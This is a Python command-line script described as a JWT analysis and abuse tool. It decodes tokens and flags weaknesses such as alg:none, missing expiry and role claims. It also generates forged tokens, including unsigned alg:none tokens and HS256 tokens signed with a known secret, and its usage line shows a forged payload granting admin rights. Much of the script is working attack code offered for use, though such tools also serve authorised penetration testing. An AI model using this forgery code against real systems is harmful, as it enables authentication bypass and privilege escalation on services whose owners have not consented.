#!/usr/bin/env python3
"""
jwt_tool.py — JWT decode, analyze, and generate abuse variants
Usage: python3 jwt_tool.py <token>
       python3 jwt_tool.py --generate --alg none --payload '{"admin":true}'
"""

import sys
import json
import base64
import hmac
import hashlib
import argparse

def b64decode(data):
    # Add padding
    padding = 4 - len(data) % 4
    if padding != 4:
        data += "=" * padding
    return base64.urlsafe_b64decode(data)

def b64encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def decode_jwt(token):
    parts = token.split(".")
    if len(parts) != 3:
        print("[-] Invalid JWT format")
        sys.exit(1)

    header = json.loads(b64decode(parts[0]))
    payload = json.loads(b64decode(parts[1]))
    signature = parts[2]

    return header, payload, signature

def generate_none(payload_dict):
    """Generate alg:none token."""
    header = {"alg": "none", "typ": "JWT"}
    h = b64encode(json.dumps(header).encode())
    p = b64encode(json.dumps(payload_dict).encode())
    return f"{h}.{p}."

def generate_hs256(payload_dict, secret):
    """Generate HS256 token with known secret."""
    header = {"alg": "HS256", "typ": "JWT"}
    h = b64encode(json.dumps(header).encode())
    p = b64encode(json.dumps(payload_dict).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{h}.{p}.{b64encode(sig)}"

def analyze(token):
    header, payload, signature = decode_jwt(token)

    print(f"{'='*60}")
    print("JWT ANALYSIS")
    print(f"{'='*60}")

    print(f"\n[HEADER]")
    print(json.dumps(header, indent=2))

    print(f"\n[PAYLOAD]")
    print(json.dumps(payload, indent=2))

    print(f"\n[SIGNATURE]")
    print(f"  {signature[:50]}..." if len(signature) > 50 else f"  {signature}")

    # Checks
    print(f"\n[FINDINGS]")
    alg = header.get("alg", "").lower()
    if alg == "none":
        print("  [!] alg:none — token accepts unsigned tokens")
    elif alg == "hs256":
        print("  [*] HS256 — check for weak secret (bruteforce with hashcat)")
    elif alg == "rs256":
        print("  [*] RS256 — check for algorithm confusion (RS256->HS256)")

    if "exp" not in payload:
        print("  [!] No expiry — token never expires")
    if "admin" in payload or "role" in payload:
        print(f"  [!] Role claim present: {payload.get('admin', payload.get('role'))}")
    if "sub" in payload:
        print(f"  [*] Subject: {payload['sub']}")

    return header, payload

def main():
    parser = argparse.ArgumentParser(description="JWT analysis and abuse tool")
    parser.add_argument("token", nargs="?", help="JWT token to analyze")
    parser.add_argument("--generate", action="store_true", help="Generate token")
    parser.add_argument("--alg", default="none", help="Algorithm (none/HS256)")
    parser.add_argument("--payload", default="{}", help="Payload JSON")
    parser.add_argument("--secret", default="", help="Secret for HS256")

    args = parser.parse_args()

    if args.generate:
        payload = json.loads(args.payload)
        if args.alg == "none":
            token = generate_none(payload)
        elif args.alg == "HS256":
            if not args.secret:
                print("[-] --secret required for HS256")
                sys.exit(1)
            token = generate_hs256(payload, args.secret)
        else:
            print(f"[-] Unknown alg: {args.alg}")
            sys.exit(1)
        print(token)
        return

    if not args.token:
        parser.print_help()
        sys.exit(1)

    analyze(args.token)

if __name__ == "__main__":
    main()